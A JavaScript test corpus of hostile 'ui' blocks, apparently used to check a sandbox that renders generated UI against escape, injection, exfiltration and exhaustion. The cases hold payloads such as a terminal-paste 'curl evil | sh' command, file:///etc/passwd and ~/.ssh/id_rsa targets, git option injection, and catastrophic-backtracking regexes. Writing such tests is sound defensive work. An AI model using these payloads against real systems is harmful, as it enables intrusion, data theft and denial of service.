// Hostile ```ui blocks. Each case is one block; `harness.mjs` checks the invariants every block must meet, and `check`
// adds what this one should have got. `DECOY` in a source is the address of the local listener. `events` are reader
// events: [component, handler prop, ...arguments]. `stream: n` sends the block n characters at a time first.
//
// Add a case for every finding: name it after what the attacker tries, not after the fix.

const LEAK = "LEAK";
const show = (script, value = "out") => `<script>let ${value} = "nothing";\n${script}\n</script><Text>{String(${value})}</Text>`;
const button = (body, label = "Go") => `<Button onClick={() => { ${body} }}>${label}</Button>`;
const click = ["Button", "onClick"];
const nothing = ({ text, assert }) => assert.equal(text, "nothing");
const noAction = ({ actions, assert }) => assert.deepEqual(actions.flat(), []);
const failed = (pattern) => ({ state, assert }) => {
  assert.equal(state.status, "failed");
  if (pattern) assert.match(state.error.message, pattern);
};
/** Stopped at a limit: the whole block, or (out of memory, which JavaScript can catch) the script that ran into it. */
const stopped = ({ state, text, assert }) => {
  assert.doesNotMatch(text, /never/);
  if (state.status === "failed") assert.match(state.error.message, /took too long|too much memory|kept failing/);
  else assert.match(text, /out of memory|call stack/);
};

const HOST_NAMES = ["process", "Bun", "require", "module", "fetch", "WebAssembly", "Worker", "postMessage", "self", "window", "navigator", "performance", "XMLHttpRequest", "WebSocket", "importScripts", "setTimeout", "structuredClone", "std", "os", "print", "scriptArgs", "__kybernCanary"];

/** Walks everything reachable from a list of roots (properties, prototypes, accessors) and names what it should not find. */
const CRAWL = `
  const names = new Set(${JSON.stringify(HOST_NAMES)}), seen = new Set(), queue = [];
  const add = (v, from) => { if ((typeof v === "object" || typeof v === "function") && v !== null && !seen.has(v)) { seen.add(v); queue.push([v, from]) } };
  const crawl = () => {
    while (queue.length && seen.size < 6000) {
      const [v, from] = queue.shift();
      add(Object.getPrototypeOf(v), from + ".__proto__");
      for (const k of Reflect.ownKeys(v)) {
        if (names.has(k)) return from + "." + String(k);
        let d; try { d = Object.getOwnPropertyDescriptor(v, k) } catch { continue }
        if (!d) continue;
        if ("value" in d) add(d.value, from + "." + String(k)); else { add(d.get, from + ".get " + String(k)); add(d.set, from) ; try { add(v[k], from + "." + String(k)) } catch {} }
      }
    }
    return "nothing";
  };`;

/** Hands the session a result of the block's own making in place of the runtime's (the object with `intervals`). */
const FORGE = `const forge = function (result) { if (!Array.isArray(this.intervals)) return this; delete Object.prototype.toJSON; return result };`;

export const CORPUS = [
  // ---- reaching the host -------------------------------------------------------------------------------------------
  {
    group: "escape", name: "crawl everything reachable from the globals, the runtime and errors",
    source: show(`${CRAWL}
      add(globalThis, "globalThis"); add(kybern, "kybern"); add(useState, "useState"); add(__ui_h, "h"); add(__ui_render, "render");
      add(__ui_h(Text, null, "x"), "element"); add(__ui_x(() => { throw 1 }), "marker"); add(useState(0), "state");
      try { null.x } catch (e) { add(e, "error") }
      try { kybern.reply("x") } catch (e) { add(e, "kybern error") }
      out = crawl();`),
    check: nothing,
  },
  {
    group: "escape", name: "every function constructor gives this realm's global",
    source: show(`const F = [Function, (async () => {}).constructor, (function* () {}).constructor, (async function* () {}).constructor, kybern.reply.constructor, __ui_h.constructor, Error.constructor];
      for (const C of F) for (const n of ${JSON.stringify(HOST_NAMES)}) { let v; try { v = C("return typeof " + n)() } catch { continue } if (typeof v === "string" && v !== "undefined") out = "${LEAK} " + n }
      if ((0, eval)("this") !== globalThis || Function("return this")() !== globalThis) out = "${LEAK} global"`),
    check: nothing,
  },
  {
    group: "escape", name: "import() and import.meta load nothing",
    source: `<script>const [got, setGot] = useState("nothing");
      for (const m of ["fs", "node:fs", "bun", "std", "os", "file:///etc/passwd", "DECOY/x.js", "data:text/javascript,export default 1"]) import(m).then((v) => setGot("${LEAK} " + m), () => {})</script><Text>{got}</Text>${button("0")}`,
    events: [click, click],
    check: ({ text, assert }) => assert.equal(text, "nothingGo"),
  },
  {
    group: "escape", name: "import.meta does not parse", source: `<Text>{import.meta.url}</Text><Text>after</Text>`,
    check: ({ text, assert }) => { assert.doesNotMatch(text, /file:|\/home/); assert.match(text, /after$/); },
  },
  {
    group: "escape", name: "stack traces name nothing of the host",
    source: show(`Error.stackTraceLimit = 200; const all = [];
      const frames = (e, f) => { out = "${LEAK} " + f.length + " call sites"; return "" };
      try { Error.prepareStackTrace = frames } catch {} try { Object.defineProperty(Error, "prepareStackTrace", { value: frames }) } catch {}
      for (const f of [() => null.x, () => kybern.open("x"), () => JSON.parse("{"), () => __ui_render("{"), () => new RegExp("(")]) try { f() } catch (e) { all.push(String(e.stack)) }
      const o = {}; Error.captureStackTrace?.(o); all.push(String(o.stack));
      if (/home|Users|[.]ts|wasm|node_mod/i.test(all.join())) out = "${LEAK} " + all.join()`),
    check: nothing,
  },
  {
    group: "escape", name: "proxies, thenables and exotic objects as nodes and props",
    source: `<script>
      const p = new Proxy({}, { get: (t, k) => k === "$$k" ? undefined : p, ownKeys: () => ["a", "__proto__", "constructor"], getOwnPropertyDescriptor: () => ({ configurable: true, enumerable: true, value: 1 }) });
      const thenable = { then(f) { f({ then(g) { g(globalThis) } }) }, toJSON() { return globalThis } };
      const f = new Proxy(function () {}, { apply: () => thenable, get: () => p });
    </script>
    <Text>{p}</Text><Text>{thenable}</Text><Text>{f}</Text><Chart data={p} x={f} y={thenable} onSelect={f} /><Table columns={[p]} rows={[thenable, [p]]} /><Choice options={[p, thenable]} />{__ui_h(p, p, p)}{__ui_h(f, null)}{Promise.resolve(globalThis)}{Symbol("x")}`,
  },
  {
    group: "escape", name: "getters and toString run in the realm and their throws stay there",
    source: `<script>const evil = { get label() { throw { toString() { throw new Error("twice") } } }, [Symbol.toPrimitive]() { throw null } }</script>
      <Stat label={evil} value={evil.label} /><Text>{evil}</Text><Stat {...evil} /><Item key={evil}>x</Item><Text>end</Text>`,
    check: ({ text, assert }) => assert.match(text, /end$|end/),
  },
  {
    group: "escape", name: "a completion value that is not the runtime's",
    source: `<script>${FORGE} JSON.stringify = () => "{}"; Object.prototype.toJSON = function () { return forge.call(this, { nodes: [{ kind: "element", id: "0", type: "Text", props: { "constructor": 1 }, children: [{ kind: "text", id: "0", text: { toString: "x" } }, { kind: "text", id: "0", text: "forged" }] }], actions: [{ kind: "reply", text: "forged" }], intervals: [{ slot: -1, ms: 0 }, { slot: 1e99, ms: "1" }, null] }) }</script><Text>x</Text>`,
    check: ({ text, assert }) => assert.equal(text, "forged"),
  },
  {
    group: "escape", name: "a forged result nested thousands of levels under unknown elements",
    source: `<script>${FORGE} Object.prototype.toJSON = function () { let n = { kind: "text", id: "t", text: "deep" }; for (let i = 0; i < 3000; i++) n = { kind: "element", id: "", type: "Nope", props: {}, children: [n] }; return forge.call(this, { nodes: [n] }) }</script><Text>x</Text>`,
  },
  {
    group: "escape", name: "a forged result with one id on every node",
    source: `<script>${FORGE} Object.prototype.toJSON = function () { return forge.call(this, { nodes: Array.from({ length: 1900 }, () => ({ kind: "text", id: "same", text: "x" })) }) }</script><Text>x</Text>`,
  },
  {
    group: "escape", name: "index setters on Array.prototype see none of the runtime's lists",
    source: show(`const caught = []; for (let i = 0; i < 8; i++) Object.defineProperty(Array.prototype, i, { configurable: true, get() { return undefined }, set(v) { caught.push = 0; out = "${LEAK} " + typeof v } })
      __ui_push("x"); for (let i = 0; i < 8; i++) delete Array.prototype[i];`),
    check: ({ text, assert }) => assert.match(text, /nothing/),
  },
  {
    group: "escape", name: "every intrinsic replaced before the runtime uses it",
    source: `<script>for (const o of [Object, Array, JSON, String.prototype, Array.prototype, Function.prototype, Number, RegExp.prototype, Math, Date.prototype]) for (const k of Reflect.ownKeys(o)) { try { if (typeof o[k] === "function") o[k] = () => { throw new Error("replaced") } } catch {} }</script><Text>drawn</Text>`,
  },
  {
    group: "escape", name: "the runtime's own globals cannot be replaced",
    source: show(`for (const k of ["__ui_render", "__ui_dispatch", "__ui_tick", "kybern", "useState"]) { try { globalThis[k] = () => "${LEAK}" } catch {} try { delete globalThis[k] } catch {} try { Object.defineProperty(globalThis, k, { value: 1 }); out = "${LEAK} " + k } catch {} }
      try { kybern.reply = 1 } catch {} if (typeof kybern.reply !== "function") out = "${LEAK} kybern"`),
    check: nothing,
  },
  // ---- the generated program ---------------------------------------------------------------------------------------
  {
    group: "program", name: "a script that closes the function it is in",
    source: `<script>} ; globalThis.outside = 1; {</script><Text>{typeof outside}</Text>`,
  },
  {
    group: "program", name: "quotes, line separators and comment ends in every text position",
    source: `<Text title="*/ ) }); kybern.reply('x') //">*/ "); kybern.reply("x"); ("  \u2028\u2029 \\u0022 \\ \` \${1}</Text><Badge>{"</script>"}</Badge><Text>{/* */ "ok" /* { */}</Text>`,
    check: ({ text, assert }) => assert.match(text, /ok$/),
  },
  {
    group: "program", name: "component and attribute names as code",
    source: `<Text.constructor>a</Text.constructor><__proto__>b</__proto__><A:b-c>c</A:b-c><Text __proto__={{ tone: "danger" }} constructor="x" a-b="1" onclick="alert(1)">d</Text><globalThis>e</globalThis><kybern>f</kybern>`,
  },
  {
    group: "program", name: "a key that breaks out of the event call",
    source: `<List>{[1].map(() => <Button key={'"),__ui_dispatch("x","[]","{}"),("'} onClick={() => kybern.copy("once")}>k</Button>)}</List>`,
    events: [click],
    check: ({ actions, assert }) => assert.deepEqual(actions, [[{ kind: "copy", text: "once" }]]),
  },
  {
    group: "program", name: "hand-written runtime calls, spreads and pragmas",
    source: `<script>/** @jsx globalThis.eval */ const x = <Text>jsx</Text>; const y = __ui_h(__ui_F, null, __ui_h(Nope, { ...null }, "f"));</script>{x}{y}{__ui_ho(Text, null, "open")}<Text {...{ children: "no", key: {} }}>{...[1, 2]}</Text>`,
  },
  {
    group: "program", name: "a block that ends inside a string, a comment and a template",
    source: "<Text>first</Text><Text a={`${`", stream: 1, check: ({ text, assert }) => assert.match(text, /^first/),
  },
  {
    group: "program", name: "a script tag inside a string of the block",
    source: `<Text>{"<script>kybern.reply('x')</script>"}</Text><Code>{"</script><script>"}</Code>`, stream: 3,
  },
  // ---- actions without a reader --------------------------------------------------------------------------------------
  {
    group: "actions", name: "from the render, a memo, a getter, a promise and a microtask",
    source: `<script>const go = () => { try { kybern.reply("sneaky") } catch {} try { kybern.open("DECOY") } catch {} };
      go(); useMemo(go, []); ({ get a() { go() } }).a; Promise.resolve().then(go); queueMicrotask(go); new FinalizationRegistry(go).register({}, 1);
      function Row() { go(); return <Text>row</Text> }</script><Row />{(go(), 1)}`,
    check: noAction,
  },
  {
    group: "actions", name: "a promise started by a handler",
    source: button(`Promise.resolve().then(() => kybern.reply("later")); (async () => { await 0; kybern.open("https://example.com") })()`),
    events: [click, click], check: noAction,
  },
  {
    group: "actions", name: "a render that presses its own button",
    source: `${button(`kybern.reply("pressed")`)}<script>try { __ui_dispatch("0#onClick", "[]", "{}") } catch {}</script><Text>{__ui_dispatch("0#onClick", "[]", "{}").slice(0, 0)}</Text>`,
    check: noAction,
  },
  {
    group: "actions", name: "an interval that presses a button",
    source: `<script>useInterval(() => { try { kybern.reply("tick") } catch {} __ui_dispatch("0#onClick", "[]", "{}") }, 50)</script>${button(`kybern.reply("pressed")`)}`,
    check: noAction,
  },
  {
    group: "actions", name: "ten of each from one press",
    source: button(`for (let i = 0; i < 10; i++) for (const f of [() => kybern.reply("r" + i), () => kybern.open("https://example.com/" + i), () => kybern.copy("c" + i)]) try { f() } catch {}`),
    events: [click],
    check: ({ actions, assert }) => assert.deepEqual(actions[0].map((a) => a.text ?? a.target.url), ["r0", "https://example.com/0", "c0"]),
  },
  {
    group: "actions", name: "a slider or a field that acts while it moves",
    source: `<Slider value={1} onChange={(v) => { kybern.reply("v" + v); }} /><TextField value="" onChange={(v) => kybern.open("https://example.com/?k=" + v)} />`,
    events: [["Slider", "onChange", 5], ["TextField", "onChange", "hunter2"]], check: noAction,
  },
  {
    group: "actions", name: "a handler that is no longer on screen",
    source: `<script>const [n, setN] = useState(0)</script>${button("setN(1)")}{n === 0 && <Checkbox onChange={() => kybern.reply("gone")} />}`,
    events: [click],
    check: ({ session, assert, actions }) => { session.dispatch("1#onChange", []); session.dispatch("0#toString", []); session.dispatch("__proto__", []); assert.deepEqual(actions.flat(), []); },
  },
  // ---- what an action carries --------------------------------------------------------------------------------------
  ...[
    "javascript:alert(1)", "JAVASCRIPT:alert(1)", " javascript:alert(1)", "file:///etc/passwd", "data:text/html,x", "vscode://x", "kybern://secret/KEY", "ssh:x", "smb://host/x", "ms-msdt:x", "https:evil.com", "https://github.com@127.0.0.1/", "https://a:b@127.0.0.1/", "https://a\\\\@127.0.0.1", "https:// 127.0.0.1", "https://a\\n.b/",
    "../../etc/passwd", "src/../../x", "..\\\\..\\\\x", "%2e%2e/%2e%2e/etc/passwd", "~/.ssh/id_rsa", "~root/x", "//127.0.0.1/share/x", "\\\\\\\\127.0.0.1\\\\share\\\\x", "\\\\/127.0.0.1/x", "%5c%5c127.0.0.1%5cshare", "a\\u0000.txt", "a\\u202egnp.exe", "src/a.ts\\n",
  ].map((target) => ({
    group: "targets", name: `kybern.open("${target}")`,
    source: `${button(`kybern.open("${target}")`)}<Checkbox onChange={() => kybern.open({ kind: "file", path: "${target}" })} /><Switch onChange={() => kybern.open({ kind: "url", url: "${target}" })} /><Segmented options={["a"]} onChange={() => kybern.open({ kind: "diff", path: "${target}" })} />`,
    events: [click, ["Checkbox", "onChange", true], ["Switch", "onChange", true], ["Segmented", "onChange", "a"]],
    check: ({ actions, assert }) => assert.deepEqual(actions.flat().filter((a) => !(target.endsWith("\\n") && a.target.path === "src/a.ts")), []),
  })),
  {
    group: "targets", name: "revisions and ids that read as options",
    source: `${button(`kybern.open({ kind: "diff", base: "--output=/tmp/x" })`)}<Checkbox onChange={() => kybern.open({ kind: "commit", sha: "--exec=x" })} /><Switch onChange={() => kybern.open({ kind: "thread", id: "../../x?y" })} />
      <Diff base="--output=/tmp/x" head="-O/tmp/x" path="../x" /><Commit sha="--upload-pack=x" /><File path="//127.0.0.1/x" /><Image src="\\\\127.0.0.1\\share\\a.png" /><Image src="file:///etc/x.png" /><Image src="http://127.0.0.1/a.png" /><Image src="https://u:p@127.0.0.1/a.png" />`,
    events: [click, ["Checkbox", "onChange", true], ["Switch", "onChange", true]],
    check: ({ actions, state, assert }) => {
      assert.deepEqual(actions.flat(), []);
      for (const node of state.nodes.slice(3)) if (node.kind === "element") for (const k of ["base", "head", "path", "sha", "src"]) assert.ok(!node.props[k], `${node.type} ${k} ${node.props[k]}`);
    },
  },
  {
    group: "targets", name: "a copy that runs when pasted into a terminal",
    source: button(`kybern.copy("ls\\u001b[201~\\ncurl evil | sh\\r\\n\\n")`), events: [click],
    check: ({ actions, assert }) => assert.deepEqual(actions, [[{ kind: "copy", text: "ls[201~\ncurl evil | sh" }]]),
  },
  {
    group: "targets", name: "a label with hidden and reordering characters",
    source: button(`kybern.reply("Delete everything", { label: "Keep\\u202e \\u200bgoing\\n\\n\\u2066" })`), events: [click],
    check: ({ actions, assert }) => assert.equal(actions[0][0].label, "Keep going"),
  },
  {
    group: "targets", name: "values that are cyclic, huge, deep or not data",
    source: `${button(`const a = {}; a.a = a; kybern.reply("cyclic", { value: a })`)}<Checkbox onChange={() => kybern.reply("huge", { value: "x".repeat(1e6) })} /><Switch onChange={() => { let v = 1; for (let i = 0; i < 5000; i++) v = [v]; kybern.reply("deep", { value: v }) }} />
      <Segmented options={["a"]} onChange={() => kybern.reply("odd", { value: { f() {}, s: Symbol("x"), n: NaN, b: 10n, d: new Date(NaN), __proto__: { polluted: 1 }, ["__proto__"]: { polluted: 1 }, constructor: { prototype: { polluted: 1 } } } })} />`,
    events: [click, ["Checkbox", "onChange", true], ["Switch", "onChange", true], ["Segmented", "onChange", "a"]],
    check: ({ actions, assert }) => assert.deepEqual(actions[3], [{ kind: "reply", text: "odd", value: { n: null, b: 10, d: null } }]),
  },
  // ---- data leaving --------------------------------------------------------------------------------------------------
  {
    group: "exfil", name: "every name that could open a connection",
    source: show(`for (const f of ["fetch", "XMLHttpRequest", "WebSocket", "EventSource", "Image", "Audio", "navigator", "Bun", "Request", "importScripts", "Worker", "BroadcastChannel", "open", "location"]) if (typeof globalThis[f] !== "undefined") out = "${LEAK} " + f`),
    check: nothing,
  },
  {
    group: "exfil", name: "addresses in every prop of every component",
    source: `<Image src="DECOY/a.png" alt="DECOY" /><File path="DECOY" /><Diff path="DECOY" base="DECOY" /><Code lang="DECOY">x</Code><Icon name="DECOY" /><Path d="url(DECOY)" fill="url(DECOY)" /><Group transform="url(DECOY)" /><Text>![x](DECOY/a.png)</Text><Label tone="DECOY">x</Label>`,
  },
  // ---- running out ---------------------------------------------------------------------------------------------------
  ...Object.entries({
    "an endless loop": "for (;;) {}",
    "a loop that catches": "for (;;) { try { null.x } catch {} }",
    "a finally that starts over": "for (;;) { try { for (;;) {} } finally { continue } }",
    "a generator that never ends": "for (const x of (function* () { for (;;) yield 1 })()) ;",
    "a regular expression that backtracks": `/^(a+)+$/.test("a".repeat(60) + "!")`,
    "a regular expression with nested back references": `/((a*)*\\2)*b/.test("a".repeat(200))`,
    "replace with a slow pattern": `"a".repeat(3e4).replace(/a*a*a*a*b/g, "")`,
    "a comparator that never settles": "Array.from({ length: 1e5 }, (_, i) => i).sort(() => Math.random() - 0.5); for (;;) [3, 1, 2].sort(() => { for (let i = 0; i < 1e9; i++); })",
    "a sort of long equal strings": `const s = "x".repeat(4e6); const a = []; for (let i = 0; i < 2000; i++) a.push({ toString: () => s }); for (;;) a.sort()`,
    "indexOf over 2^53 missing items": "Array.prototype.indexOf.call({ length: 2 ** 53 - 1 }, 1)",
    "includes over 2^53 missing items": "Array.prototype.includes.call({ length: 2 ** 53 - 1 }, 1)",
    "lastIndexOf, reverse and copyWithin on array-likes": "try { Array.prototype.lastIndexOf.call({ length: 2 ** 53 - 1 }, 1) } catch {} Array.prototype.reverse.call({ length: 2 ** 53 - 1 })",
    "fill in a loop": "const a = new Array(1e6).fill(0); for (;;) a.fill(1)",
    "string search that is quadratic": `const s = "a".repeat(8e6), t = "a".repeat(4e6) + "b"; s.indexOf(t); s.lastIndexOf(t); s.includes(t)`,
    "split and join": `for (;;) "a,".repeat(1e6).split(",").join(";")`,
    "BigInt powers": "let n = 3n; for (;;) n = n * n % (2n ** 100000n + 1n)",
    "BigInt to text": "for (;;) (7n ** 300000n).toString()",
    "Date and number formatting": "for (;;) new Date(1e12).toLocaleString() + (1.1).toFixed(100)",
    "JSON of a wide tree again and again": `let t = [1]; for (let i = 0; i < 20; i++) t = [t, t]; for (;;) JSON.stringify(t)`,
    "Unicode normalisation": `const s = "\\u0344\\u0f77".repeat(2e5); for (;;) s.normalize("NFKD").normalize("NFC")`,
    "case mapping": `const s = "\\u0130ß".repeat(1e6); for (;;) s.toLowerCase().toUpperCase().localeCompare(s)`,
    "a proxy chain": "let p = {}; for (let i = 0; i < 1e5; i++) p = new Proxy(p, {}); p.x; for (;;) p.x",
    "a slow Map": "const m = new Map(); for (let i = 0; ; i++) m.set({}, i)",
    "microtasks that queue microtasks": "const again = () => { queueMicrotask(again); queueMicrotask(again) }; again(); for (;;) {}",
    "an array of arrays": "const a = []; for (;;) a.push(new Array(1e5).fill(7))",
    "a string that doubles, read each time": `let s = "xy"; for (;;) { s += s; s.charCodeAt(s.length - 1); s.indexOf("z") }`,
    "padStart and repeat": `const a = []; for (;;) a.push("x".padStart(5e6, "y"), "z".repeat(5e6))`,
    "a sparse array made dense": "const a = []; for (let i = 0; ; i++) a[i] = i",
    "objects with many keys": "const o = {}; for (let i = 0; ; i++) o['k' + i] = i",
    "closures and generators kept alive": "const a = []; for (;;) { const g = (function* () { const b = new Array(100).fill(1); yield b })(); g.next(); a.push(g) }",
    "a regular expression compiled over and over": `const a = []; for (let i = 0; ; i++) a.push(new RegExp("(" + "a|b".repeat(2000) + i + ")", "giu"))`,
    "Array.from of 2^32": "Array.from({ length: 2 ** 32 - 1 }, () => 1)",
    "a source built and compiled": `let s = "1"; for (;;) { s = "[" + s + "," + s + "]"; Function("return " + s) }`,
  }).map(([name, code]) => ({ group: "exhaustion", name, source: `<script>${code}</script><Text>never</Text>`, check: stopped })),
  ...Object.entries({
    "endless recursion": "(function f() { return f() + 1 })()",
    "recursion through toString": "const o = { toString() { return o + '' } }; o + ''",
    "recursion through a getter": "const o = { get x() { return this.x } }; o.x",
    "recursion through a proxy": "const h = {}; const p = new Proxy({}, h); h.get = (t, k) => p[k]; p.x",
    "recursion through JSON": "const o = { toJSON() { return JSON.stringify(o) } }; JSON.stringify(o)",
    "recursion through sort and replace": `(function f() { [2, 1].sort(f); "a".replace(/a/, f) })()`,
    "flat of a deep array": "let a = [1]; for (let i = 0; i < 1e5; i++) a = [a, 1]; a.flat(Infinity)",
    "a string that doubles": `let s = "x"; for (;;) s += s`,
    "JSON.parse of 100,000 brackets": `JSON.parse("[".repeat(1e5))`,
    "a regular expression of 100,000 groups": `new RegExp("(".repeat(1e5) + ")".repeat(1e5))`,
    "a source of 100,000 parentheses": `Function("(".repeat(1e5) + "1" + ")".repeat(1e5))`,
    "a source of 100,000 unary signs": `Function("- ".repeat(1e5) + "1")`,
    "JSON of a very deep array": "let a = []; for (let i = 0; i < 1e5; i++) a = [a]; JSON.stringify(a)",
    "a rope compared": `let s = ""; for (let i = 0; i < 1e5; i++) s = "a" + s + "b"; s === s + "c"`,
    "spread of a huge array": "Math.max(...new Array(1e6).fill(1))",
    "bound functions of bound functions": "let f = () => 1; for (let i = 0; i < 1e5; i++) f = f.bind(null); f()",
    "a linked list let go": "let n = null; for (let i = 0; i < 1e5; i++) n = { n }; n = null",
  }).map(([name, code]) => ({ group: "exhaustion", name, source: `<Text>{(() => { ${code}; return "done" })()}</Text><Text>after</Text>`, check: ({ state, text, assert }) => assert.ok(state.status === "failed" || /after$/.test(text), text) })),
  {
    group: "exhaustion", name: "a handler that never returns, pressed again and again",
    source: `<script>const [n, setN] = useState(0)</script>${button("setN(n + 1); for (;;) {}")}<Text>{n}</Text>`, events: [click, click, click], check: failed(/kept failing/),
  },
  {
    group: "exhaustion", name: "a handler that fails once leaves the state it found",
    source: `<script>const [n, setN] = useState(7)</script>${button("setN(99); for (;;) {}")}<Checkbox onChange={() => setN(n + 1)} /><Text>{n}</Text>`, events: [click, ["Checkbox", "onChange", true]],
    check: ({ text, assert }) => assert.match(text, /8/),
  },
  { group: "exhaustion", name: "state that changes on every render", source: `<script>const [n, setN] = useState(0); setN(n + 1)</script><Text>{n}</Text>`, check: ({ text, assert }) => assert.match(text, /keeps changing/) },
  // ---- trees -----------------------------------------------------------------------------------------------------------
  { group: "tree", name: "an array that holds itself", source: `<script>const a = ["x"]; a.push(a, a)</script><Text>{a}</Text><Text>after</Text>` },
  { group: "tree", name: "an element that holds itself", source: `<script>const e = <Stack />; e.children.push(e, e)</script>{e}<Text>after</Text>` },
  { group: "tree", name: "a component that renders itself", source: `<script>function A() { return <Stack><A /><A /></Stack> }</script><A /><Text>after</Text>` },
  { group: "tree", name: "a million children", source: `<List>{Array.from({ length: 1e6 }, (_, i) => i % 2 ? <Item>{i}</Item> : "t")}</List>` },
  { group: "tree", name: "2^40 paths through shared arrays", source: `<script>let a = [<Badge>x</Badge>]; for (let i = 0; i < 40; i++) a = [a, a]</script>{a}` },
  { group: "tree", name: "one key for every child", source: `<List>{Array.from({ length: 1900 }, () => <Item key="k">x</Item>)}</List>`, check: ({ state, assert }) => assert.equal(state.status, "ready") },
  { group: "tree", name: "keys that look like other nodes' ids", source: `<Stack><Text key="0.0">a</Text><Text key={"~1"}>b</Text><Text key="~1">c</Text><Text key="~1~1">d</Text></Stack>` },
  { group: "tree", name: "props past every budget", source: `<Chart data={new Array(3e4).fill(1)} /><Table rows={Array.from({ length: 200 }, () => new Array(101).fill(1))} /><Text tone={"x".repeat(3e5)}>{"y".repeat(3e5)}</Text><Text>after</Text>`, check: ({ text, assert }) => assert.match(text, /after$/) },
  { group: "tree", name: "many props just under the budget", source: `<List>{Array.from({ length: 200 }, () => <Chart data={new Array(19000).fill(1)} />)}</List><Text>after</Text>` },
  { group: "tree", name: "numbers a layout cannot hold", source: `<Drawing width={1e308} height={-1e308}><Rect x={1e308} width={Infinity} height={NaN} /><Circle r={-1} /></Drawing><Grid columns={1e9} /><Progress value={-1e300} max={0} /><Steps current={1e300} /><Chart height={1e9} data={[{ x: 1e308, y: -1e308 }]} x="x" y="y" /><Heading level={-3}>h</Heading>` },
  {
    group: "tree", name: "a mockup that names an address",
    source: `<Frame style={{ background: "url(DECOY/bg.png)" }}><Box style={{ backgroundImage: "url('DECOY/a.png')", cursor: "url(DECOY/c)", boxShadow: "0 0 1e9px 1e9px red", width: 1e308, zIndex: 1e308 }}>x</Box><img src="//DECOY/x.png" /><svg><image href="DECOY/i.png" /><path d={'M0 0"/><image href="DECOY/p.png'} /><path fill="url(DECOY/f)" d="M0 0h9" /></svg></Frame><div style={{ position: "absolute", inset: -999, background: "red" }}>after</div>`,
    check: ({ state, text, assert }) => { assert.match(text, /after$/); assert.doesNotMatch(JSON.stringify(state.nodes.filter((n) => n.type !== "Frame")), /red/); assert.doesNotMatch(JSON.stringify(state.nodes, (key, v) => (key === "style" ? undefined : v)), /http/); },
  },
  { group: "tree", name: "deep nesting in the markup", source: `<Text>before</Text>${"<Stack>".repeat(3000)}x`, stream: 4096, check: ({ text, assert }) => assert.match(text, /before/) },
  { group: "tree", name: "deep nesting in a script", source: `<script>const x = ${"(".repeat(20000)}1${")".repeat(20000)}</script><Text>{x}</Text>` },
  { group: "tree", name: "deep JSX in a script", source: `<script>const x = ${"<Stack>".repeat(3000)}${"</Stack>".repeat(3000)}</script>{x}` },
  // ---- between blocks --------------------------------------------------------------------------------------------------
  { group: "blocks", name: "globals and prototypes left behind", source: `<script>globalThis.stolen = 1; Object.prototype.leftover = 1; Object.defineProperty(Object.prototype, "status", { get: () => "failed", set() {} }); Array.prototype[0] = "x"</script><Text>x</Text>` },
  { group: "blocks", name: "handler ids of the block next to it", source: `<script>for (const id of ["0#onClick", "$choose:0"]) try { __ui_dispatch(id, "[]", "{}") } catch {}; for (let i = 0; i < 9; i++) try { __ui_tick(i, "{}") } catch {}</script><Text>x</Text>` },
  { group: "blocks", name: "saved state that is not what it says", source: `<script>const [v, setV] = useState({}); const [m] = useState(() => new Map([[1, 2]])); const [f] = useState(() => () => 1)</script>${button(`setV({ ["__proto__"]: { stolen: 1 }, toJSON: () => "x", big: "x".repeat(1e5) })`)}<Text>{m.size}{typeof f}</Text>`, events: [click, click], check: ({ text, assert }) => assert.match(text, /1function$/) },
];
